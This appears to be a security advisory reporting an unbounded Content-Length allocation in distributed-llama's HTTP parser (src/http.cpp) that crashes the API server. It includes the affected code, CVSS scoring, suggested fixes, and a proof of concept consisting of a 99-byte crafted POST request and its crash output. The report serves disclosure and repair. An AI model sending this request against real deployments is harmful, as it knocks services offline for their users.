# Unauthenticated Content-Length header causes unbounded allocation and terminates dllama-api / systemone-api (CWE-770)

Upstream issue: https://github.com/b4rtaz/distributed-llama/issues/312

---

**Target:** b4rtaz/distributed-llama, `src/http.cpp` (`readHttpRequest`, `handleHttpRequest`), current `main` at commit `a92737f02c45323155f7eb49cb638b3f8dab4b3e` (2026-12-25)
**CWE:** CWE-770 (Allocation of Resources Without Limits or Throttling); CWE-248 (Uncaught Exception)
**CVSS v3.1:** `AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H = 7.5` (High)

## Summary

`readHttpRequest()` parses the HTTP `Content-Length` header with `std::stoi()` and passes the result directly to `std::vector<char>(contentLength)` without any upper bound. A single 99-byte unauthenticated HTTP POST declaring `Content-Length: 2147483647` triggers a ~2 GiB allocation and an uncaught `std::bad_alloc` in the request thread, terminating the entire `dllama-api` / `systemone-api` process.

## Affected code

`src/http.cpp`:

```cpp
// :65-95  readHttpRequest()
int contentLength = 0;
...
if (key == "Content-Length") {
    contentLength = std::stoi(value);   // no upper bound; may be up to INT_MAX
    ...
}
...
if (contentLength > 0) {
    if (extraReadPastHeader.size() > static_cast<size_t>(contentLength))
        throw HttpRequestException("Received more body data than Content-Length header said");
    contentLength -= extraReadPastHeader.size();

    std::vector<char> body(contentLength);  // :91 -> up to 2 GiB allocation
    socket.read(body.data(), body.size());
    ...
}
```

`handleHttpRequest()` (`src/http.cpp:225-240`) catches only `NnTransferSocketException`, `HttpRequestException`, and `NnExecutorException` (lines 232, 234, 236). `std::bad_alloc` is not caught and propagates out of the detached pthread's start routine, invoking `std::terminate()`.

The same function also accumulates `headerData.append(buffer)` (line 44) in an unbounded loop until `\r\n\r\n` or `\n\n` is seen, so oversized headers are a second unbounded-allocation path in the same parser.

The Makefile builds without `-DNDEBUG`, so `assert()`-based checks in the JSON parser are active in production builds as well; neither affects this allocation path.

## Entry points and affected products

* `server()` in `src/dllama-api.cpp` builds `std::vector<Route>` and calls `HttpServer(context->args->host, context->args->port, routes)` (`HttpServer::run()` in `src/http.cpp`).
* `src/systemone-api.cpp` uses the same `src/http.cpp` implementation.
* Both listeners are unauthenticated by default; the request reaches `readHttpRequest()` before route dispatch, chat-template processing, or any model/inference state is touched.

## Proof of concept

Verified on `main` at `a92737f02c453` (Linux x86-64, GCC 13.3, `make -j8 dllama-api`). To avoid exhausting the test host's memory, the server was run under a 256 MiB virtual-memory cap, representative of the Raspberry Pi / home-device deployments this project targets:

```sh
make -j8 dllama-api
(ulimit -v 262144; ./dllama-api --port 9990 --nthreads 4 --max-seq-len 1024 \
    --temperature 0 --buffer-float-type q80 \
    --model <model.m> --tokenizer <tokenizer.t>) &
python3 poc_http_content_length_oom.py 127.0.0.1 9990
```

`poc_http_content_length_oom.py` sends exactly 99 bytes:

```http
POST /v1/chat/completions HTTP/1.1
Host: localhost
Content-Length: 2147483647

{}
```

Result (server stdout/stderr, also reproduced with an unmodified `src/http.cpp` + `src/nn/nn-socket.cpp` harness):

```text
terminate called after throwing an instance of 'std::bad_alloc'
  what():  std::bad_alloc
```

The server exits immediately after the single request. Without a memory cap, the process either allocates ~2 GiB per request (emptying host memory across concurrent request threads) or blocks in `socket.read()` waiting for 2 GiB of body bytes; both outcomes deny service to legitimate clients.

## Impact

Any host that can reach the API port can terminate `dllama-api` or `systemone-api` with a single unauthenticated ~100-byte request, repeatedly. No model file, credentials, or user interaction is required. Because each HTTP connection is handled in a separate detached thread, concurrent requests amplify memory consumption linearly.

## Suggested fix

1. Cap `Content-Length` at a configurable maximum (e.g. 1-16 MiB depending on max context) and reject larger values with `HTTP/1.1 413 Payload Too Large`.
2. Reject negative or non-numeric `Content-Length` values, and use `std::stoll` with full-string consumption checks.
3. Cap accumulated header bytes (e.g. 64 KiB) before `headerData.append()`.
4. Catch `std::bad_alloc` and `std::exception` in `handleHttpRequest()` so a single malformed request returns `400`/`413` instead of terminating the process.
